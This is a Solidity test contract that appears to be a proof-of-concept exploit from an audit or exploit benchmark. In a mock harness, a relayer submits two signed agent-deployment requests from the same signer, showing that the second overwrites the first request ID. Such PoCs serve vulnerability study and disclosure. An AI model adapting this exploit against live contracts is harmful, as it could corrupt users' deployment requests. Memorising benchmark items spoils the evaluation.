// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_205_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);

        _victim(signer);
        _attacker(relayer);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(signer, 1);

        string memory prop = "proposal";
        string memory url1 = "https://a.example";
        string memory url2 = "https://b.example";
        bytes32 pid = projectId;

        bytes memory sig1 = _sign(pk, pid, prop, url1);
        bytes memory sig2 = _sign(pk, pid, prop, url2);

        vm.startPrank(relayer);
        blueprint.createAgentWithSigWithNFT(pid, prop, address(0), url1, sig1, 1);

        try blueprint.createAgentWithSigWithNFT(pid, prop, address(0), url2, sig2, 1) {
            // Both calls succeeded: the second request should not have overwritten the first.
            bytes32 reqId = keccak256(
                abi.encodePacked(block.timestamp, signer, prop, block.chainid, pid, uint256(0))
            );
            assertEq(blueprint.getLatestDeploymentRequestID(signer), reqId, "request id mismatch");
        } catch {
            vm.stopPrank();
            assertTrue(false, "second signed request reverted; no overwrite occurred");
        }
        vm.stopPrank();
    }

    function _sign(uint256 pk, bytes32 pid, string memory prop, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
